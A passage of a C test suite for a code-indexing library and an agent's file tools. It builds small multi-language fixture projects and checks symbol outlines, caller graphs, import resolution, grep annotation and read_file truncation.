    CHECK(write_whole_file(pcmake, cmake_src, strlen(cmake_src)) == 0);

    ci_options opts2 = { .cache_dir = cdir2 };
    codeindex *ci2 = codeindex_open(d2, &opts2);
    CHECK(ci2 != NULL);
    /* Import-aware graph resolves flush() in app.ts to pkg_b/store.ts, NOT pkg_a/store.ts */
    char *sb_b = codeindex_symbol(ci2, "flush", "pkg_b/store.ts", false, true);
    char *sb_a = codeindex_symbol(ci2, "flush", "pkg_a/store.ts", false, true);
    CHECK(sb_b && strstr(sb_b, "runApp (app.ts:3)"));
    CHECK(sb_a && !strstr(sb_a, "runApp"));
    free(sb_b); free(sb_a);

    /* Manifest search & outline across Cargo.toml, package.json, go.mod, CMakeLists.txt */
    char *ms = codeindex_search(ci2, "dependencies serde express", NULL, NULL, 10);
    CHECK(ms && strstr(ms, "Cargo.toml") && strstr(ms, "serde") && strstr(ms, "package.json") && strstr(ms, "express"));
    free(ms);
    char *mo = codeindex_outline(ci2, "go.mod,CMakeLists.txt", 100);
    CHECK(mo && strstr(mo, "klauspost/compress") && strstr(mo, "tsdb_bin"));
    free(mo);

    codeindex_free(ci2);
    codeindex_clear_cache(d2, cdir2);
    rmdir(cdir2);
    unlink(pa); unlink(pb); unlink(papp); unlink(pcargo); unlink(ppkg); unlink(pgo); unlink(pcmake);
    rmdir(suba); rmdir(subb); rmdir(d2);

    /* C & Java optimizations: C extern "C", fn-ptr typedef, globals, static linkage, meson/Makefile vars;
     * Java nested classes, interfaces, enum methods, Javadoc over @Annotations, import static / wildcard,
     * qualified Parent.method callers, pom.xml & build.gradle.kts manifests. */
    char tpl3[] = "/tmp/cilib3_XXXXXX";
    char *d3 = mkdtemp(tpl3);
    CHECK(d3 != NULL);
    if (!d3) return;
    char d3_c[512], d3_ja[512], d3_jb[512], d3_jt[512], cdir3[512];
    snprintf(cdir3, sizeof cdir3, "%s/.cache", d3);
    snprintf(d3_c, sizeof d3_c, "%s/csrc", d3); mkdir_p(d3_c);
    snprintf(d3_ja, sizeof d3_ja, "%s/src/main/java/com/acme/core", d3); mkdir_p(d3_ja);
    snprintf(d3_jb, sizeof d3_jb, "%s/src/main/java/com/acme/other", d3); mkdir_p(d3_jb);
    snprintf(d3_jt, sizeof d3_jt, "%s/src/test/java/com/acme/core", d3); mkdir_p(d3_jt);

    char pf[14][512];
    snprintf(pf[0], sizeof pf[0], "%s/csrc/api.h", d3);
    snprintf(pf[1], sizeof pf[1], "%s/csrc/a.c", d3);
    snprintf(pf[2], sizeof pf[2], "%s/csrc/b.c", d3);
    snprintf(pf[3], sizeof pf[3], "%s/meson.build", d3);
    snprintf(pf[4], sizeof pf[4], "%s/Makefile", d3);
    snprintf(pf[5], sizeof pf[5], "%s/src/main/java/com/acme/core/Storage.java", d3);
    snprintf(pf[6], sizeof pf[6], "%s/src/main/java/com/acme/core/MathUtil.java", d3);
    snprintf(pf[7], sizeof pf[7], "%s/src/main/java/com/acme/other/MathUtil.java", d3);
    snprintf(pf[8], sizeof pf[8], "%s/src/main/java/com/acme/core/Engine.java", d3);
    snprintf(pf[9], sizeof pf[9], "%s/src/main/java/com/acme/core/Handlers.java", d3);
    snprintf(pf[10], sizeof pf[10], "%s/src/test/java/com/acme/core/EngineTest.java", d3);
    snprintf(pf[11], sizeof pf[11], "%s/pom.xml", d3);
    snprintf(pf[12], sizeof pf[12], "%s/build.gradle.kts", d3);

    const char *c_hdr =
        "#ifdef __cplusplus\nextern \"C\" {\n#endif\n"
        "typedef int (*event_cb)(void *ctx, int code);\n"
        "int process_batch(\n"
        "    int count,\n"
        "    event_cb cb);\n"
        "#ifdef __cplusplus\n}\n#endif\n";
    const char *c_a =
        "#include \"api.h\"\n"
        "static const struct { int id; const char *tag; } ROUTE_TABLE[] = { { 1, \"a\" } };\n"
        "/**\n * Internal private helper for unit A.\n */\n"
        "static int local_step(int x) { return x + ROUTE_TABLE[0]; }\n"
        "int process_batch(int count, event_cb cb) {\n"
        "    return cb ? cb(0, local_step(count)) : local_step(count);\n"
        "}\n";
    const char *c_b =
        "#include \"api.h\"\n"
        "int run_other(void) {\n"
        "    return process_batch(1, 0) + local_step(2);\n"
        "}\n";
    const char *meson_src =
        "project('fastdb', 'c')\n"
        "zdep = dependency('zlib')\n"
        "executable('fastdb_cli', 'csrc/a.c', dependencies: [zdep])\n";
    const char *make_src =
        "CC = gcc\n"
        "CFLAGS = -O2 -Wall\n"
        "LDFLAGS = -lz\n"
        "all:\n\t$(CC) $(CFLAGS) csrc/a.c\n";
    const char *j_iface =
        "package com.acme.core;\n"
        "import java.io.IOException;\n"
        "public interface Storage {\n"
        "    void flushAll()\n"
        "        throws IOException;\n"
        "}\n";
    const char *j_math_core =
        "package com.acme.core;\n"
        "public class MathUtil {\n"
        "    public static int clampVal(int v) { return v < 0 ? 0 : v; }\n"
        "}\n";
    const char *j_math_other =
        "package com.acme.other;\n"
        "public class MathUtil {\n"
        "    public static int clampVal(int v) { return v; }\n"
        "}\n";
    const char *j_engine =
        "package com.acme.core;\n"
        "import static com.acme.core.MathUtil.clampVal;\n"
        "import java.io.IOException;\n"
        "public class Engine implements Storage {\n"
        "    public static class Builder {\n"
        "        public Engine build() { return new Engine(); }\n"
        "    }\n"
        "    public enum State {\n"
        "        READY(1),\n"
        "        STOPPED(2);\n"
        "        public int code() { return 1; }\n"
        "    }\n"
        "    /**\n"
        "     * Flushes pending segments to disk safely.\n"
        "     * @throws IOException on I/O failure\n"
        "     */\n"
        "    @Override\n"
        "    @SuppressWarnings(\"unused\")\n"
        "    public void flushAll()\n"
        "        throws IOException {\n"
        "        clampVal(42);\n"
        "    }\n"
        "}\n";
    const char *j_handlers =
        "package com.acme.core;\n"
        "public class Handlers {\n"
        "    public static void auditLog(String m) {}\n"
        "    public static class OrderHandler {\n"
        "        public void handle() { auditLog(\"order\"); }\n"
        "    }\n"
        "    public static class PaymentHandler {\n"
        "        public void handle() { auditLog(\"pay\"); }\n"
        "    }\n"
        "}\n";
    const char *j_test =
        "package com.acme.core;\n"
        "public class EngineTest {\n"
        "    void testFlush() throws Exception { new Engine().flushAll(); }\n"
        "}\n";
    const char *pom_src =
        "<project>\n"
        "  <groupId>com.acme</groupId>\n"
        "  <artifactId>acme-db</artifactId>\n"
        "  <version>1.2.3</version>\n"
        "  <dependencies>\n"
        "    <dependency>\n"
        "      <groupId>com.fasterxml.jackson.core</groupId>\n"
        "      <artifactId>jackson-databind</artifactId>\n"
        "      <version>2.17.2</version>\n"
        "    </dependency>\n"
        "  </dependencies>\n"
        "</project>\n";
    const char *gradle_src =
        "plugins {\n"
        "    id(\"org.springframework.boot\") version \"3.3.0\"\n"
        "}\n"
        "dependencies {\n"
        "    implementation(\"io.netty:netty-all:4.1.112.Final\")\n"
        "}\n";

    const char *srcs[13] = {
        c_hdr, c_a, c_b, meson_src, make_src,
        j_iface, j_math_core, j_math_other, j_engine, j_handlers, j_test, pom_src, gradle_src
    };
    for (int i = 0; i < 13; i++) CHECK(write_whole_file(pf[i], srcs[i], strlen(srcs[i])) == 0);

    ci_options opts3 = { .cache_dir = cdir3 };
    codeindex *ci3 = codeindex_open(d3, &opts3);
    CHECK(ci3 != NULL);

    /* C checks: fn-ptr typedef + extern "C" prototype + global table + static internal linkage + meson/Makefile */
    char *co = codeindex_outline(ci3, "csrc/api.h,csrc/a.c,Makefile,meson.build", 100);
    CHECK(co && strstr(co, "event_cb") && strstr(co, "process_batch") && strstr(co, "ROUTE_TABLE") &&
          strstr(co, "CFLAGS") && strstr(co, "fastdb_cli"));
    free(co);

    char *cs_loc = codeindex_symbol(ci3, "local_step", "csrc/a.c", false, true);
    CHECK(cs_loc && strstr(cs_loc, "process_batch (csrc/a.c:") && !strstr(cs_loc, "run_other") &&
          strstr(cs_loc, "Internal private helper"));
    free(cs_loc);

    /* Multi-line header prototype is demoted below .c definition in search */
    char *cs_pb = codeindex_search(ci3, "process_batch", NULL, NULL, 5);
    CHECK(cs_pb && strstr(cs_pb, "csrc/a.c") && !strstr(cs_pb, "csrc/api.h"));
    free(cs_pb);

    /* Java checks: interface method, nested class Builder.build, enum method State.code (and NOT enum constants), Javadoc over @Override */
    char *jo = codeindex_outline(ci3, "src/main/java/com/acme/core/Storage.java,src/main/java/com/acme/core/Engine.java", 100);
    CHECK(jo && strstr(jo, "Storage.void flushAll()") && strstr(jo, "Builder.public Engine build()") &&
          strstr(jo, "State.public int code()") && strstr(jo, "Engine.public void flushAll()") &&
          strstr(jo, "throws IOException") && !strstr(jo, "READY") && !strstr(jo, "STOPPED"));
    free(jo);

    char *jf = codeindex_symbol(ci3, "Engine.flushAll", NULL, false, true);
    CHECK(jf && strstr(jf, "Flushes pending segments") && strstr(jf, "(1 in tests)"));
    free(jf);

    /* Java import static resolution: Engine.flushAll -> core/MathUtil.clampVal, NOT other/MathUtil */
    char *jc_core = codeindex_symbol(ci3, "clampVal", "com/acme/core/MathUtil.java", false, true);
    char *jc_other = codeindex_symbol(ci3, "clampVal", "com/acme/other/MathUtil.java", false, true);
    CHECK(jc_core && strstr(jc_core, "Engine.flushAll"));
    CHECK(jc_other && !strstr(jc_other, "Engine.flushAll"));
    free(jc_core); free(jc_other);

    /* Qualified Parent.method callers: both OrderHandler.handle and PaymentHandler.handle preserved */
    char *jaud = codeindex_symbol(ci3, "auditLog", NULL, false, true);
    CHECK(jaud && strstr(jaud, "OrderHandler.handle") && strstr(jaud, "PaymentHandler.handle"));
    free(jaud);

    /* Java Maven & Gradle manifests */
    char *jm = codeindex_search(ci3, "maven gradle dependencies jackson netty", NULL, NULL, 10);
    CHECK(jm && strstr(jm, "pom.xml") && strstr(jm, "jackson-databind") &&
          strstr(jm, "build.gradle.kts") && strstr(jm, "netty-all"));
    free(jm);

    /* Root code_map Dirs/Test summary + one-shot code_outline("tests") coverage overview */
    char *cm3 = codeindex_map(ci3, NULL, 2000);
    CHECK(cm3 && strstr(cm3, "Dirs:") && strstr(cm3, "Test files: 1"));
    free(cm3);
    char *to3 = codeindex_outline(ci3, "tests", 100);
    CHECK(to3 && strstr(to3, "EngineTest.java") &&
          strstr(to3, "Production files with test references") && strstr(to3, "Engine.java") &&
          strstr(to3, "Production files without detected test references") && strstr(to3, "Handlers.java"));
    free(to3);

    /* Fast single-file ci_file_outline & ci_annotate_grep + zero-extra-tool smart read_file/grep */
    int nsym_j = 0;
    char *fo = ci_file_outline("Engine.java", j_engine, strlen(j_engine), 50, &nsym_j);
    CHECK(fo && nsym_j >= 4 && strstr(fo, "Builder.public Engine build()") && strstr(fo, "Engine.public void flushAll()"));
    free(fo);

    /* 1-3 matches keep inline path:line: format; >=4 matches group under one header with deduplicated symbols */
    char graw[3072];
    snprintf(graw, sizeof graw, "%s:20:        clampVal(42);\n%s:1:package com.acme.core;\n", pf[8], pf[8]);
    char *gann = ci_annotate_grep(graw, strlen(graw), NULL, 8192);
    CHECK(gann && strstr(gann, ":20: [Engine.flushAll L") && strstr(gann, "clampVal(42);") &&
          strstr(gann, ":1:package com.acme.core;"));
    free(gann);

    snprintf(graw, sizeof graw,
             "%s:20:        clampVal(42);\n%s:21:        clampVal(99);\n%s:22:        clampVal(7);\n%s:1:package com.acme.core;\n",
             pf[8], pf[8], pf[8], pf[8]);
    gann = ci_annotate_grep(graw, strlen(graw), NULL, 8192);
    CHECK(gann && strstr(gann, "[Engine.flushAll L") && strstr(gann, "clampVal(42);") &&
          strstr(gann, "clampVal(99);") && strstr(gann, "1: package com.acme.core;"));
    /* Deduplicated symbol header: [Engine.flushAll L appears only once even for 3 matches in flushAll */
    const char *first_hdr = gann ? strstr(gann, "[Engine.flushAll L") : NULL;
    CHECK(first_hdr && !strstr(first_hdr + 1, "[Engine.flushAll L"));
    free(gann);

    /* Huge single minified line is capped at 220 chars and never hides subsequent matches */
    sbuf mraw; sb_init(&mraw);
    sb_printf(&mraw, "%s:1:", pf[8]);
    for (int k = 0; k < 400; k++) sb_putc(&mraw, 'x');
    sb_printf(&mraw, "\n%s:20:        clampVal(42);\n", pf[8]);
    char *mann = ci_annotate_grep(mraw.data, mraw.len, NULL, 8192);
    CHECK(mann && strstr(mann, "...[+") && strstr(mann, "clampVal(42);"));
    free(mann);
    sb_free(&mraw);

    /* Smart read_file (>800L code file) & zero extra code_* schemas in tools_definitions() */
    char bigp[512];
    snprintf(bigp, sizeof bigp, "%s/csrc/big.c", d3);
    sbuf big; sb_init(&big);
    sb_puts(&big, "/* header */\n");
    for (int fni = 0; fni < 90; fni++) {
        sb_printf(&big, "int helper_fn_%d(int x) {\n", fni);
        for (int k = 0; k < 7; k++) sb_printf(&big, "    x += %d;\n", k);
        sb_puts(&big, "    return x;\n}\n");
    }
    CHECK(write_whole_file(bigp, big.data, big.len) == 0);
    sb_free(&big);

    bool prev_idx = g_cfg.index;
    g_cfg.index = true;
    cJSON *tdefs = tools_definitions();
    char *tdefs_s = cJSON_PrintUnformatted(tdefs);
    CHECK(tdefs_s && strstr(tdefs_s, "\"read_file\"") && strstr(tdefs_s, "\"grep\"") &&
          !strstr(tdefs_s, "\"code_outline\"") && !strstr(tdefs_s, "\"code_search\"") && !strstr(tdefs_s, "\"code_symbol\""));
    free(tdefs_s);
    cJSON_Delete(tdefs);

    /* Smart list_dir: file/test counts, small-dir inline listing, single-child chain collapsing */
    cJSON *largs = cJSON_CreateObject();
    cJSON_AddStringToObject(largs, "path", d3);
    sbuf lout; sb_init(&lout);
    CHECK(tools_execute("list_dir", largs, &lout) == TOOL_OK);
    CHECK(strstr(lout.data, "csrc/") && strstr(lout.data, "big.c") && strstr(lout.data, "1 test"));
    sb_free(&lout);
    cJSON_Delete(largs);
    char srcd[512]; snprintf(srcd, sizeof srcd, "%s/src", d3);
    largs = cJSON_CreateObject();
    cJSON_AddStringToObject(largs, "path", srcd);
    sb_init(&lout);
    CHECK(tools_execute("list_dir", largs, &lout) == TOOL_OK);
    CHECK(strstr(lout.data, "main/java/com/acme/") && strstr(lout.data, "test/java/com/acme/core/"));
    sb_free(&lout);
    cJSON_Delete(largs);
    /* Target single-child auto-descent: list_dir(src/main) descends to src/main/java/com/acme/ */
    char maind[512]; snprintf(maind, sizeof maind, "%s/src/main", d3);
    largs = cJSON_CreateObject();
    cJSON_AddStringToObject(largs, "path", maind);
    sb_init(&lout);
    CHECK(tools_execute("list_dir", largs, &lout) == TOOL_OK);
    CHECK(strstr(lout.data, "main/java/com/acme/") && strstr(lout.data, "core/") && strstr(lout.data, "other/"));
    sb_free(&lout);
    cJSON_Delete(largs);

    /* Huge non-code file (>800L) caps un-ranged read_file to 160L; explicit offset/limit reads verbatim */
    char lockp[512]; snprintf(lockp, sizeof lockp, "%s/big.lock", d3);
    sbuf lkf; sb_init(&lkf);
    for (int k = 1; k <= 900; k++) sb_printf(&lkf, "entry_%d = \"1.0.%d\"\n", k, k);
    CHECK(write_whole_file(lockp, lkf.data, lkf.len) == 0);
    sb_free(&lkf);
    cJSON *lkr = cJSON_CreateObject();
    cJSON_AddStringToObject(lkr, "path", lockp);
    sbuf lkout; sb_init(&lkout);
    CHECK(tools_execute("read_file", lkr, &lkout) == TOOL_OK);
    CHECK(strstr(lkout.data, "[large non-code file") && strstr(lkout.data, "entry_160") && !strstr(lkout.data, "entry_500"));
    sb_free(&lkout);
    cJSON_AddNumberToObject(lkr, "offset", 890);
    cJSON_AddNumberToObject(lkr, "limit", 15);
    sb_init(&lkout);
    CHECK(tools_execute("read_file", lkr, &lkout) == TOOL_OK);
    CHECK(strstr(lkout.data, "entry_900") && !strstr(lkout.data, "[large non-code file"));
    sb_free(&lkout);
    cJSON_Delete(lkr);
    unlink(lockp);

    /* Broad multi-file grep (>100 lines total) caps runaway file (>20 matches) to first 12 + summary */
    sbuf braw; sb_init(&braw);
    for (int k = 1; k <= 35; k++) sb_printf(&braw, "noisy.c:%d:    match_line_%d();\n", k, k);
    for (int k = 1; k <= 80; k++) sb_printf(&braw, "other_%d.c:5:    hit();\n", k);
    char *bann = ci_annotate_grep(braw.data, braw.len, NULL, 32768);
    CHECK(bann && strstr(bann, "match_line_12()") && !strstr(bann, "match_line_30()") &&
          strstr(bann, "+23 more matches in this file") && strstr(bann, "other_80.c:5:hit();"));
    free(bann);
    sb_free(&braw);

    cJSON *rargs = cJSON_CreateObject();
    cJSON_AddStringToObject(rargs, "path", bigp);
    sbuf rout; sb_init(&rout);
    CHECK(tools_execute("read_file", rargs, &rout) == TOOL_OK);
    CHECK(strstr(rout.data, "[outline of") && strstr(rout.data, "helper_fn_89"));
    sb_free(&rout);
    /* Session deduplication: identical unchanged >=2 KB outline returns compact stub until cache cleared */
    sb_init(&rout);
    CHECK(tools_execute("read_file", rargs, &rout) == TOOL_OK);
    CHECK(strstr(rout.data, "[already read earlier in this session and unchanged"));
    sb_free(&rout);
    tools_read_cache_clear();
    /* Offset without limit on a >320L remaining range defaults to a 250-line window (not 2000L) */
    cJSON_AddNumberToObject(rargs, "offset", 100);
    sb_init(&rout);
    CHECK(tools_execute("read_file", rargs, &rout) == TOOL_OK);
    CHECK(strstr(rout.data, "[showing lines 100-349;") && strstr(rout.data, "offset=350"));
    sb_free(&rout);
    cJSON_Delete(rargs);

    rargs = cJSON_CreateObject();
    cJSON_AddStringToObject(rargs, "path", bigp);
    cJSON_AddNumberToObject(rargs, "offset", 1);
    cJSON_AddNumberToObject(rargs, "limit", 12);
    sb_init(&rout);
    CHECK(tools_execute("read_file", rargs, &rout) == TOOL_OK);
    CHECK(!strstr(rout.data, "[outline of") && strstr(rout.data, "helper_fn_0"));
    sb_free(&rout);
    cJSON_Delete(rargs);

    cJSON *gargs = cJSON_CreateObject();
    cJSON_AddStringToObject(gargs, "pattern", "helper_fn_89");
    cJSON_AddStringToObject(gargs, "path", bigp);
    sbuf gout; sb_init(&gout);
    CHECK(tools_execute("grep", gargs, &gout) == TOOL_OK);
    CHECK(strstr(gout.data, "[helper_fn_89 L"));
    sb_free(&gout);
    cJSON_Delete(gargs);

    /* Real git-repo directory grep (exercises git grep --untracked + :(exclude) pathspecs) */
    gargs = cJSON_CreateObject();
    cJSON_AddStringToObject(gargs, "pattern", "tools_read_cache_clear");
    cJSON_AddStringToObject(gargs, "path", "src");
    cJSON_AddStringToObject(gargs, "include", "*.c");
    sb_init(&gout);
    CHECK(tools_execute("grep", gargs, &gout) == TOOL_OK);
    CHECK(strstr(gout.data, "src/tools.c:") && strstr(gout.data, "tools_read_cache_clear"));
    sb_free(&gout);
    cJSON_Delete(gargs);
    g_cfg.index = prev_idx;
    unlink(bigp);

    codeindex_free(ci3);
    codeindex_clear_cache(d3, cdir3);
    rmdir(cdir3);
    for (int i = 0; i < 13; i++) unlink(pf[i]);
    rmdir(d3_c); rmdir(d3_ja); rmdir(d3_jb); rmdir(d3_jt);
    char tmpd[512];
    snprintf(tmpd, sizeof tmpd, "%s/src/main/java/com/acme", d3); rmdir(tmpd);
    snprintf(tmpd, sizeof tmpd, "%s/src/main/java/com", d3); rmdir(tmpd);
    snprintf(tmpd, sizeof tmpd, "%s/src/main/java", d3); rmdir(tmpd);
    snprintf(tmpd, sizeof tmpd, "%s/src/main", d3); rmdir(tmpd);
    snprintf(tmpd, sizeof tmpd, "%s/src/test/java/com/acme", d3); rmdir(tmpd);
    snprintf(tmpd, sizeof tmpd, "%s/src/test/java/com", d3); rmdir(tmpd);
    snprintf(tmpd, sizeof tmpd, "%s/src/test/java", d3); rmdir(tmpd);
    snprintf(tmpd, sizeof tmpd, "%s/src/test", d3); rmdir(tmpd);
    snprintf(tmpd, sizeof tmpd, "%s/src", d3); rmdir(tmpd);
    rmdir(d3);
}

static void test_codeindex_paths(void) {
    char tpl[] = "/tmp/cipaths_XXXXXX";
    char *dir = mkdtemp(tpl);
    CHECK(dir != NULL);
    if (!dir) return;
    char cdir[512], p[768];
    snprintf(cdir, sizeof cdir, "%s/.cache", dir);
    mkdir_p(cdir);

    /* Create subdirectories */
    char sub[512];
    const char *dirs[] = {
        "src/a", "src/b", "src/prod", "other/b", "pypkg/sub", "gosrc/pkg/wal", "gosrc/cmd", "rust/sub", "jvm", "tests", "common", "many"
    };
    for (size_t i = 0; i < sizeof dirs / sizeof *dirs; i++) {
        snprintf(sub, sizeof sub, "%s/%s", dir, dirs[i]);
        mkdir_p(sub);
    }

    /* 1. Long function call-graph recall (200+ non-call identifiers before a call near the bottom) */
    sbuf longc; sb_init(&longc);
    sb_puts(&longc, "int target_bottom_fn(int x) { return x + 1; }\n");
    sb_puts(&longc, "int huge_caller_fn(void) {\n    int acc = 0;\n");
    for (int i = 0; i < 160; i++) sb_printf(&longc, "    int local_var_idx_%d = %d; acc += local_var_idx_%d;\n", i, i, i);
    sb_puts(&longc, "    acc += target_bottom_fn(acc);\n");
    sb_puts(&longc, "    acc += target_bottom_fn(acc + 2);\n");
    sb_puts(&longc, "    return acc;\n}\n");
    sb_puts(&longc, "int mid_caller(void) { return huge_caller_fn(); }\n");
    sb_puts(&longc, "int entry_fn(void) { return mid_caller(); }\n");
    /* Cycle test */
    sb_puts(&longc, "int cyc_a(int n) { return n > 0 ? cyc_b(n - 1) : 0; }\n");
    sb_puts(&longc, "int cyc_b(int n) { return cyc_a(n - 1); }\n");
    /* Non-callable ref test: a variable holding function pointer shouldn't be in callers */
    sb_puts(&longc, "static int (*fn_holder)(int) = target_bottom_fn;\n");
    /* Callback ref inside a function: must appear in other refs and impact */
    sb_puts(&longc, "int invoke_cb(int (*fn)(int)) { return fn(1); }\n");
    sb_puts(&longc, "int register_cb(void) { return invoke_cb(target_bottom_fn); }\n");
    snprintf(p, sizeof p, "%s/src/a/flow.c", dir);
    CHECK(write_whole_file(p, longc.data, longc.len) == 0);
    sb_free(&longc);

    /* Sibling header + consumer file for C/C++ affected-files test */
    const char *flow_h = "int target_bottom_fn(int x);\n";
    snprintf(p, sizeof p, "%s/src/a/flow.h", dir);
    CHECK(write_whole_file(p, flow_h, strlen(flow_h)) == 0);
    const char *prod_c = "#include \"../a/flow.h\"\nint use_via_hdr(void) { return 0; }\n";
    snprintf(p, sizeof p, "%s/src/prod/consumer.c", dir);
    CHECK(write_whole_file(p, prod_c, strlen(prod_c)) == 0);

    /* Test file calling entry_fn and target_bottom_fn */
    const char *test_c =
        "#include \"../src/a/flow.c\"\n"
        "void test_flow_suite(void) { target_bottom_fn(5); entry_fn(); }\n";
    snprintf(p, sizeof p, "%s/tests/test_flow.c", dir);
    CHECK(write_whole_file(p, test_c, strlen(test_c)) == 0);

    /* 2. Relative imports (../b/util vs other/b/util) + comment-stripped JS imports + TS extends/implements */
    const char *js_base =
        "export interface Runnable { run(): void; }\n"
        "export class BaseWorker { start(): void {} }\n"
        "export function helperUtil(): number { return 42; }\n";
    snprintf(p, sizeof p, "%s/src/b/util.ts", dir);
    CHECK(write_whole_file(p, js_base, strlen(js_base)) == 0);

    const char *js_wrong =
        "export function helperUtil(): number { return -1; }\n";
    snprintf(p, sizeof p, "%s/other/b/util.ts", dir);
    CHECK(write_whole_file(p, js_wrong, strlen(js_wrong)) == 0);

    const char *js_main =
        "// import { fake } from \"../../other/b/util\";\n"
        "/* from \"../../other/b/util\" */\n"
        "import { BaseWorker, Runnable, helperUtil } from \"../b/util\";\n"
        "export class RealWorker extends BaseWorker implements Runnable {\n"
        "    run(): void { helperUtil(); }\n"
        "}\n";
    snprintf(p, sizeof p, "%s/src/a/main.ts", dir);
    CHECK(write_whole_file(p, js_main, strlen(js_main)) == 0);

    /* Pure re-export file (n_uses == 0) must still record deps/rdeps! */
    const char *js_barrel = "export * from \"./util\";\n";
    snprintf(p, sizeof p, "%s/src/b/index.ts", dir);
    CHECK(write_whole_file(p, js_barrel, strlen(js_barrel)) == 0);

    /* 3. Python: from x import a, b + inheritance + relative import */
    const char *py_base =
        "class PyBase:\n"
        "    def run(self):\n"
        "        return 1\n";
    snprintf(p, sizeof p, "%s/pypkg/base.py", dir);
    CHECK(write_whole_file(p, py_base, strlen(py_base)) == 0);
    const char *py_helper =
        "def py_calc(x):\n"
        "    return x * 2\n";
    snprintf(p, sizeof p, "%s/pypkg/sub/helper.py", dir);
    CHECK(write_whole_file(p, py_helper, strlen(py_helper)) == 0);
    const char *py_child =
        "from ..base import PyBase\n"
        "from . import helper\n"
        "class PyChild(PyBase):\n"
        "    def run(self):\n"
        "        return helper.py_calc(3)\n";
    snprintf(p, sizeof p, "%s/pypkg/sub/child.py", dir);
    CHECK(write_whole_file(p, py_child, strlen(py_child)) == 0);

    /* 4. Go: grouped import ( ... ) + comment-stripped import */
    const char *go_wal =
        "package wal\n"
        "func AppendEntry(x int) int { return x }\n";
    snprintf(p, sizeof p, "%s/gosrc/pkg/wal/wal.go", dir);
    CHECK(write_whole_file(p, go_wal, strlen(go_wal)) == 0);
    const char *go_main =
        "package main\n"
        "// import \"github.com/org/repo/other/bad\"\n"
        "import (\n"
        "    \"fmt\"\n"
        "    \"github.com/org/repo/gosrc/pkg/wal\"\n"
        ")\n"
        "func main() { fmt.Println(wal.AppendEntry(1)) }\n";
    snprintf(p, sizeof p, "%s/gosrc/cmd/main.go", dir);
    CHECK(write_whole_file(p, go_main, strlen(go_main)) == 0);

    /* 5. Rust: impl Trait for Type + qualified Alpha::exec() vs Beta::exec() */
    const char *rs_src =
        "trait Greeter { fn greet(&self); }\n"
        "struct Alpha;\n"
        "struct Beta;\n"
        "impl Greeter for Alpha { fn greet(&self) {} }\n"
        "impl Alpha { fn exec() {} }\n"
        "impl Beta { fn exec() {} }\n"
        "fn call_alpha() { Alpha::exec(); }\n";
    snprintf(p, sizeof p, "%s/rust/lib.rs", dir);
    CHECK(write_whole_file(p, rs_src, strlen(rs_src)) == 0);
    const char *rs_top = "pub fn top_fn() {}\n";
    snprintf(p, sizeof p, "%s/rust/top.rs", dir);
    CHECK(write_whole_file(p, rs_top, strlen(rs_top)) == 0);
    const char *rs_wrong_sib = "pub fn sib_fn() {}\n";
    snprintf(p, sizeof p, "%s/rust/sibling.rs", dir);
    CHECK(write_whole_file(p, rs_wrong_sib, strlen(rs_wrong_sib)) == 0);
    const char *rs_sib = "pub fn sib_fn() {}\n";
    snprintf(p, sizeof p, "%s/rust/sub/sibling.rs", dir);
    CHECK(write_whole_file(p, rs_sib, strlen(rs_sib)) == 0);
    const char *rs_mod = "use super::top::top_fn;\npub fn call_top() { top_fn(); }\n";
    snprintf(p, sizeof p, "%s/rust/sub/mod.rs", dir);
    CHECK(write_whole_file(p, rs_mod, strlen(rs_mod)) == 0);
    const char *rs_item = "use super::sibling::sib_fn;\npub fn call_sib() { sib_fn(); }\n";
    snprintf(p, sizeof p, "%s/rust/sub/item.rs", dir);
    CHECK(write_whole_file(p, rs_item, strlen(rs_item)) == 0);

    /* 5b. Kotlin/C#/Java inheritance false-positive guards */
    const char *kt_src =
        "open class KtBase {}\n"
        "interface KtMap {}\n"
        "class KtChild(val m: KtMap) : KtBase {}\n";
    snprintf(p, sizeof p, "%s/jvm/child.kt", dir);
    CHECK(write_whole_file(p, kt_src, strlen(kt_src)) == 0);
    const char *cs_src =
        "interface CsConstraint {}\n"
        "class CsBox<T> where T : CsConstraint {}\n";
    snprintf(p, sizeof p, "%s/jvm/box.cs", dir);
    CHECK(write_whole_file(p, cs_src, strlen(cs_src)) == 0);
    const char *java_src =
        "class JBound {}\n"
        "class JBase {}\n"
        "class JGen<T extends JBound> extends JBase {}\n";
    snprintf(p, sizeof p, "%s/jvm/JGen.java", dir);
    CHECK(write_whole_file(p, java_src, strlen(java_src)) == 0);

    /* 6. >24 definitions of a common symbol name (common_op) to verify 24-def cap is removed */
    for (int i = 0; i < 30; i++) {
        char op_src[128];
        snprintf(op_src, sizeof op_src, "export function common_op(): number { return %d; }\n", i);
        snprintf(p, sizeof p, "%s/common/m%02d.ts", dir, i);
        CHECK(write_whole_file(p, op_src, strlen(op_src)) == 0);
    }
    const char *op_caller =
        "import { common_op } from \"./m29\";\n"
        "export function call_m29(): number { return common_op(); }\n";
    snprintf(p, sizeof p, "%s/common/use29.ts", dir);
    CHECK(write_whole_file(p, op_caller, strlen(op_caller)) == 0);

    /* 6b. >128 definitions of a ubiquitous name (many_get) with qualified calls */
    for (int i = 0; i < 140; i++) {
        char mg_src[160];
        snprintf(mg_src, sizeof mg_src, "export class G%03d { many_get(): number { return %d; } }\n", i, i);
        snprintf(p, sizeof p, "%s/many/g%03d.ts", dir, i);
        CHECK(write_whole_file(p, mg_src, strlen(mg_src)) == 0);
    }
    const char *mg_use =
        "import { G139 } from \"./g139\";\n"
        "export function use_g139(g: G139): number { return g.many_get(); }\n";
    snprintf(p, sizeof p, "%s/many/use139.ts", dir);
    CHECK(write_whole_file(p, mg_use, strlen(mg_use)) == 0);

    ci_options opts = { .cache_dir = cdir };
    codeindex *ci = codeindex_open(dir, &opts);
    CHECK(ci != NULL);

    /* Verify long-function call recall + deduped multi-line call sites + callback visibility */
    char *sym_tb = codeindex_symbol(ci, "target_bottom_fn", NULL, false, true);
    CHECK(sym_tb && strstr(sym_tb, "huge_caller_fn (src/a/flow.c:L") && strstr(sym_tb, ",L") &&
          !strstr(sym_tb, "fn_holder") && strstr(sym_tb, "other refs") &&
          strstr(sym_tb, "register_cb (src/a/flow.c:") && strstr(sym_tb, "(1 in tests)"));
    free(sym_tb);

    /* Verify qualified call on >128-def ubiquitous name resolves imported file */
    char *sym_mg = codeindex_symbol(ci, "G139.many_get", "many/g139.ts", false, true);
    CHECK(sym_mg && strstr(sym_mg, "use_g139 (many/use139.ts:2)"));
    free(sym_mg);

    /* Verify Rust super:: resolution: non-mod file stays in same dir; mod.rs pops one dir */
    char *dp_rs_item = codeindex_deps(ci, "rust/sub/item.rs", "deps");
